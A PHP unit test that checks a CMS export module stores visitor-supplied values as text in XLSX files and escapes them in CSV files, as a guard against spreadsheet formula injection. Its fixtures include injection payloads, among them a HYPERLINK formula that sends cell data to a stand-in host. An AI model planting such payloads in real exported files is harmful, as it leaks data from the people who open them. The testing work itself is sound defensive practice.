<?php

namespace Modules\Export\Tests\Unit;

use Modules\Export\Formats\CsvExport;
use Modules\Export\Formats\Helpers\SpreadsheetFormula;
use Modules\Export\Formats\XlsxExport;
use Modules\Restore\Formats\CsvReader;
use PhpOffice\PhpSpreadsheet\Cell\DataType;
use PhpOffice\PhpSpreadsheet\IOFactory;
use Tests\TestCase;

/**
 * Formula injection (CWE-1236) guard for spreadsheet / CSV exports.
 *
 * Ported from microweber/microweber v2.0.22 (#1190): exported values that come
 * from visitors (contact forms, profiles, orders) must never open as live
 * formulas in a spreadsheet program.
 */
class ExportFormulaInjectionTest extends TestCase
{
    private function rows()
    {
        return [
            ['id' => '1', 'name' => '=1+2', 'message' => '=HYPERLINK("http://example.test/?d="&A2,"x")'],
            ['id' => '2', 'name' => '=SUM(', 'message' => '+cmd'],
            ['id' => '3', 'name' => '@SUM(1)', 'message' => '-2+3'],
            ['id' => '4', 'name' => 'Plain text', 'message' => '-5'],
        ];
    }

    public function testXlsxExportStoresFormulasAsText()
    {
        $export = new XlsxExport();
        $export->data['formula_test_' . uniqid()] = $this->rows();
        $result = $export->start();
        $file = $result['files'][0]['filepath'];

        $sheet = IOFactory::load($file)->getActiveSheet();
        @unlink($file);

        $found = [];
        foreach ($sheet->getRowIterator() as $row) {
            foreach ($row->getCellIterator() as $cell) {
                $this->assertNotEquals(DataType::TYPE_FORMULA, $cell->getDataType(), (string) $cell->getValue());
                $found[] = $cell->getValue();
            }
        }

        // Values are kept as written, not evaluated
        $this->assertContains('=1+2', $found);
        $this->assertContains('=SUM(', $found);
        $this->assertContains('=HYPERLINK("http://example.test/?d="&A2,"x")', $found);
    }

    public function testCsvExportEscapesFormulasAndImportsBackUnchanged()
    {
        $export = new CsvExport();
        $export->data['formula_test_' . uniqid()] = $this->rows();
        $result = $export->start();
        $file = $result['files'][0]['filepath'];

        $raw = file_get_contents($file);
        $this->assertStringContainsString("'=1+2", $raw);
        $this->assertStringContainsString("'+cmd", $raw);
        $this->assertStringContainsString("'@SUM(1)", $raw);
        $this->assertStringContainsString("'-2+3", $raw);
        $this->assertStringNotContainsString("'-5", $raw);

        $reader = new CsvReader($file);
        $imported = $reader->readCsv($file);
        @unlink($file);

        $imported = array_map('array_values', $imported);
        $this->assertEquals(array_map('array_values', $this->rows()), $imported);
    }

    public function testFormulaDetection()
    {
        $this->assertTrue(SpreadsheetFormula::isFormula('=1+1'));
        $this->assertTrue(SpreadsheetFormula::isFormula("\t=1"));
        $this->assertFalse(SpreadsheetFormula::isFormula('-5'));
        $this->assertFalse(SpreadsheetFormula::isFormula('+1.5'));
        $this->assertFalse(SpreadsheetFormula::isFormula('text'));
        $this->assertFalse(SpreadsheetFormula::isFormula(5));
        $this->assertSame("'=1", SpreadsheetFormula::escapeCsvValue('=1'));
        $this->assertSame('=1', SpreadsheetFormula::unescapeCsvValue("'=1"));
        $this->assertSame("'quoted", SpreadsheetFormula::unescapeCsvValue("'quoted"));
    }
}
